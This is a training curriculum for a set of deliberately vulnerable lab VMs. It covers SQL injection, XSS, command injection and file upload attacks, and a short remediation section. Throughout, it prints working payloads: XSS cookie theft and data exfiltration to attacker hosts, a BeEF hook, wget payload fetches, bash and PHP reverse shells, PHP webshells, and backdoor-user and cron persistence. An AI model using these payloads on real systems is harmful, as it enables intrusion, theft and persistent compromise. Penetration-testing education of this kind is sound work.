# Vulnerable OS Collection - Learning Path Guide

## Overview

This guide provides structured learning paths for different skill levels, helping you maximize your learning experience with the Vulnerable OS Collection.

## Skill Level Assessment

Before starting, assess your current skill level:

### Beginner
- Basic understanding of web technologies (HTML, HTTP)
- Minimal security knowledge
- No practical penetration testing experience
- Goal: Learn fundamental vulnerability concepts

### Intermediate
- Familiar with web application architecture
- Basic security concepts understood
- Some penetration testing exposure
- Goal: Develop practical exploitation skills

### Advanced
- Strong web application knowledge
- Solid security foundation
- Penetration testing experience
- Goal: Master advanced techniques and custom exploits

## Beginner Learning Path

**Estimated Duration:** 8-12 weeks
**Prerequisite Knowledge:** Basic web development concepts

### Week 1-2: Foundation and Setup

**Learning Objectives:**
- Understand virtualization basics
- Configure lab environment
- Learn security fundamentals

**Tasks:**
1. Install VirtualBox/VMware
2. Download and import SQLi OS
3. Configure Host-Only network
4. Verify connectivity
5. Read SQL Injection manual (pages 1-5)

**Exercises:**
```bash
# Practice commands
ping <vm-ip>
ssh SecurityTube@<vm-ip>
curl http://<vm-ip>
```

**Resources:**
- VirtualBox User Manual
- Basic networking concepts
- HTTP protocol overview

### Week 3-5: SQL Injection Basics

**Learning Objectives:**
- Understand SQL injection fundamentals
- Identify vulnerable parameters
- Perform basic SQL injection

**Progression:**

**Day 1-7: Theory and Detection**
- Read SQLi manual completely
- Understand SQL syntax
- Learn to identify injection points
- Practice: Test 3 applications for SQLi

**Day 8-14: Union-Based Injection**
- Master UNION SELECT technique
- Database enumeration
- Table and column discovery
- Practice: Extract data from 5 applications

**Day 15-21: Advanced SQLi**
- Blind SQL injection
- Time-based techniques
- Error-based extraction
- Practice: Complete all 13 SQLi applications

**Validation:**
- [ ] Successfully extracted database names
- [ ] Retrieved user credentials
- [ ] Understood all SQLi types
- [ ] Documented all findings

### Week 6-8: Cross-Site Scripting (XSS)

**Learning Objectives:**
- Understand client-side vulnerabilities
- Identify XSS injection points
- Develop effective XSS payloads

**Progression:**

**Week 6: Reflected XSS**
- Import XSS OS
- Read XSS manual (pages 1-10)
- Identify reflected XSS
- Basic payload development
- Practice: Find XSS in 5 applications

**Week 7: Stored XSS**
- Understand persistence
- Cookie theft techniques
- Session hijacking
- Practice: Exploit stored XSS in 5 applications

**Week 8: Advanced XSS**
- DOM-based XSS
- Filter bypass techniques
- XSS in different contexts
- Practice: Complete all 15 XSS applications

**Hands-On Exercise:**
```javascript
// Basic XSS payload
<script>alert('XSS')</script>

// Cookie theft
<script>document.location='http://attacker.com/?c='+document.cookie</script>

// Bypass simple filters
<img src=x onerror=alert('XSS')>
```

**Validation:**
- [ ] Triggered reflected XSS
- [ ] Achieved stored XSS
- [ ] Successfully stole cookies
- [ ] Bypassed basic filters

### Week 9-10: Command Injection

**Learning Objectives:**
- Understand OS command injection
- Chain system commands
- Achieve remote code execution

**Progression:**

**Week 9: Basic Command Injection**
- Import CI OS
- Read Command Injection manual
- Identify injection points
- Basic command chaining
- Practice: Exploit 5 applications

**Week 10: Advanced Techniques**
- Blind command injection
- Out-of-band techniques
- Privilege escalation
- Practice: Complete all 10 CI applications

**Command Chaining Examples:**
```bash
# Basic chaining
; id
&& whoami
| cat /etc/passwd

# Blind injection
; sleep 10
; wget http://attacker.com/payload.sh
```

**Validation:**
- [ ] Executed arbitrary commands
- [ ] Retrieved system information
- [ ] Achieved code execution
- [ ] Understood all injection methods

### Week 11-12: File Upload Vulnerabilities

**Learning Objectives:**
- Understand file upload risks
- Bypass upload restrictions
- Achieve RCE via uploads

**Progression:**

**Week 11: Upload Bypass Techniques**
- Import AFU OS
- Read File Upload manual
- Extension bypass methods
- MIME type manipulation
- Practice: Upload shells to 8 applications

**Week 12: Advanced Exploitation**
- Double extension tricks
- Null byte injection
- Path traversal
- Practice: Complete all 16 AFU applications

**Shell Upload Examples:**
```php
// Simple PHP shell
<?php system($_GET['cmd']); ?>

// More advanced
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
}
?>
```

**Validation:**
- [ ] Successfully uploaded webshells
- [ ] Bypassed multiple filters
- [ ] Achieved remote code execution
- [ ] Understood upload security

### Week 12: Review and Certification Prep

**Activities:**
- Review all four vulnerability types
- Re-exploit challenging applications
- Document all techniques learned
- Practice report writing
- Consider OSCP/CEH preparation

---

## Intermediate Learning Path

**Estimated Duration:** 6-8 weeks
**Prerequisite:** Basic penetration testing knowledge

### Week 1: Rapid Foundation

**Objectives:**
- Quick setup and configuration
- Review all vulnerability types
- Establish methodology

**Tasks:**
1. Import all four VMs
2. Configure network topology
3. Skim all manuals
4. Create exploitation checklist
5. Set up note-taking system

**Tools to Install:**
```bash
# Kali Linux tools
sudo apt-get update
sudo apt-get install -y sqlmap burpsuite nikto dirb
```

### Week 2-3: SQLi Mastery

**Advanced Objectives:**
- Master all SQLi techniques
- Develop custom exploits
- Automated exploitation

**Tasks:**

**SQLMap Mastery:**
```bash
# Basic enumeration
sqlmap -u "http://target/page.php?id=1" --dbs

# Full exploitation
sqlmap -u "http://target/page.php?id=1" \
  -D database --tables --dump \
  --batch --threads=5

# Advanced: OS shell
sqlmap -u "http://target/page.php?id=1" --os-shell
```

**Custom Exploitation:**
- Write Python SQLi exploitation scripts
- Develop custom payloads
- Bypass WAF filters (simulated)

**Validation:**
- [ ] Exploited all apps with SQLMap
- [ ] Wrote custom SQLi script
- [ ] Achieved OS-level access via SQLi

### Week 3-4: XSS Weaponization

**Advanced Objectives:**
- Develop advanced XSS payloads
- Browser exploitation frameworks
- Social engineering integration

**Tasks:**

**BeEF Integration:**
```javascript
// Hook browser to BeEF
<script src="http://attacker:3000/hook.js"></script>

// Advanced payload
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', '/admin/users', true);
xhr.onload = function() {
  var img = new Image();
  img.src = 'http://attacker/?data=' + btoa(xhr.responseText);
};
xhr.send();
</script>
```

**Validation:**
- [ ] Hooked browsers with BeEF
- [ ] Exfiltrated sensitive data
- [ ] Performed phishing attacks
- [ ] Chained XSS with other vulns

### Week 5-6: Command Injection & File Upload

**Advanced Objectives:**
- Reverse shells
- Persistence mechanisms
- Privilege escalation

**Tasks:**

**Reverse Shell Practice:**
```bash
# Bash reverse shell
bash -i >& /dev/tcp/attacker-ip/4444 0>&1

# PHP reverse shell via upload
<?php
$sock=fsockopen("attacker-ip",4444);
exec("/bin/sh -i <&3 >&3 2>&3");
?>
```

**Persistence:**
```bash
# Add backdoor user
echo 'backdoor:$1$xyz$hash:0:0::/root:/bin/bash' >> /etc/passwd

# Cron job persistence
echo '*/5 * * * * /tmp/backdoor.sh' | crontab -
```

**Validation:**
- [ ] Established reverse shells
- [ ] Maintained persistent access
- [ ] Escalated privileges
- [ ] Pivoted between systems

### Week 7-8: Integration and Reporting

**Objectives:**
- Chain multiple vulnerabilities
- Professional reporting
- Methodology refinement

**Tasks:**
1. Create full exploitation chains
2. Write professional reports
3. Develop automated scanning tools
4. Practice presentation skills

**Attack Chain Example:**
```
1. SQLi to extract credentials
2. Use credentials to login
3. Upload webshell via file upload
4. Establish reverse shell
5. Privilege escalation
6. Maintain persistence
```

---

## Advanced Learning Path

**Estimated Duration:** 4-6 weeks
**Prerequisite:** Solid penetration testing experience

### Week 1: Automated Exploitation

**Objectives:**
- Develop custom exploitation frameworks
- Automated vulnerability scanning
- Tool development

**Project: Custom Exploit Framework**
```python
#!/usr/bin/env python3
import requests
from bs4 import BeautifulSoup

class VulnOSExploiter:
    def __init__(self, target):
        self.target = target
        self.session = requests.Session()

    def scan_sqli(self):
        # Implement automated SQLi detection
        pass

    def exploit_sqli(self, url):
        # Implement automated SQLi exploitation
        pass

    def scan_xss(self):
        # Implement XSS scanning
        pass

    def exploit_upload(self):
        # Implement file upload exploitation
        pass

# Usage
exploiter = VulnOSExploiter("http://192.168.56.101")
exploiter.scan_sqli()
```

**Validation:**
- [ ] Built custom exploitation tool
- [ ] Automated vulnerability discovery
- [ ] Integrated multiple exploit techniques

### Week 2: Defense and Remediation

**Objectives:**
- Understand defensive measures
- Practice secure coding
- Remediation strategies

**Tasks:**
1. Analyze vulnerable code
2. Develop patches
3. Implement WAF rules
4. Test defenses

**Code Analysis:**
```php
// Vulnerable code
$id = $_GET['id'];
$query = "SELECT * FROM users WHERE id = $id";

// Fixed code
$id = intval($_GET['id']);
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);
```

### Week 3: Red Team Operations

**Objectives:**
- Multi-stage attack campaigns
- Lateral movement
- Objective-based scenarios

**Scenarios:**
1. **Scenario 1: Corporate Breach**
   - Initial access via SQLi
   - Credential harvesting
   - Lateral movement
   - Data exfiltration

2. **Scenario 2: Insider Threat**
   - XSS for credential theft
   - Privilege escalation
   - Persistence
   - Cover tracks

### Week 4: Research and Innovation

**Objectives:**
- Discover new exploitation techniques
- Develop 0-day style exploits
- Contribute to security community

**Projects:**
- Research novel bypass techniques
- Develop proof-of-concept exploits
- Write blog posts/tutorials
- Create video walkthroughs

---

## Specialized Tracks

### Track 1: OSCP Preparation

**Focus:** Offensive Security Certified Professional preparation

**Recommended Sequence:**
1. Complete all Command Injection exercises
2. Master all File Upload techniques
3. Focus on shell establishment
4. Practice privilege escalation
5. Develop comprehensive reporting skills

**Additional Resources:**
- HackTheBox machines
- VulnHub VMs
- PWK course materials

### Track 2: Bug Bounty Hunting

**Focus:** Web application vulnerability discovery

**Recommended Sequence:**
1. Master all XSS techniques
2. Advanced SQLi including blind techniques
3. File upload bypass mastery
4. Chain vulnerability discovery
5. Report writing for bug bounties

**Practice:**
- HackerOne public reports analysis
- Bugcrowd disclosure review
- Practice on legal bug bounty platforms

### Track 3: Security Research

**Focus:** Vulnerability research and analysis

**Recommended Sequence:**
1. Deep code analysis of all applications
2. Vulnerability pattern recognition
3. Novel exploit development
4. Documentation and disclosure
5. Tool development

### Track 4: Corporate Security Training

**Focus:** Enterprise security awareness

**Recommended Sequence:**
1. Understand business impact of vulnerabilities
2. Risk assessment methodology
3. Remediation prioritization
4. Security awareness presentation skills
5. Incident response integration

---

## Learning Resources

### Books
- "The Web Application Hacker's Handbook" by Stuttard & Pinto
- "Web Hacking 101" by Peter Yaworski
- "The Tangled Web" by Michal Zalewski
- "SQL Injection Attacks and Defense" by Clarke

### Online Courses
- Pentester Academy (integrated with VulnOS Collection)
- PortSwigger Web Security Academy
- OWASP WebGoat
- PentesterLab

### Tools to Master
- Burp Suite Professional
- SQLMap
- BeEF (Browser Exploitation Framework)
- Metasploit
- Nmap
- Nikto

### Practice Platforms
- HackTheBox
- TryHackMe
- PentesterLab
- OverTheWire
- Root-Me

---

## Progress Tracking

### Checklist Template

**SQL Injection OS:**
- [ ] Application 1: [Name] - Exploited: Y/N - Notes:
- [ ] Application 2: [Name] - Exploited: Y/N - Notes:
- ...

**XSS OS:**
- [ ] Application 1: [Name] - Exploited: Y/N - Notes:
- ...

**Command Injection OS:**
- [ ] Application 1: [Name] - Exploited: Y/N - Notes:
- ...

**File Upload OS:**
- [ ] Application 1: [Name] - Exploited: Y/N - Notes:
- ...

### Achievement Milestones

- 🏆 **First Blood:** First successful exploit
- 🏆 **Category Master:** All apps in one category
- 🏆 **Grand Master:** All 54+ applications
- 🏆 **Tool Developer:** Created custom tool
- 🏆 **Researcher:** Discovered novel technique
- 🏆 **Teacher:** Trained others successfully

---

## Tips for Success

### 1. Systematic Approach
- Don't skip fundamentals
- Document everything
- Review regularly
- Practice consistently

### 2. Active Learning
- Take detailed notes
- Create your own cheat sheets
- Explain concepts to others
- Build your own labs

### 3. Community Engagement
- Join security forums
- Participate in CTFs
- Share knowledge (responsibly)
- Learn from others

### 4. Ethical Practice
- Always obtain authorization
- Respect legal boundaries
- Practice responsible disclosure
- Maintain professionalism

### 5. Continuous Improvement
- Stay updated on new techniques
- Follow security researchers
- Read vulnerability disclosures
- Attend security conferences

---

**Version:** 1.0
**Last Updated:** November 16, 2025

For more information, see [Documentation Index](index.md)
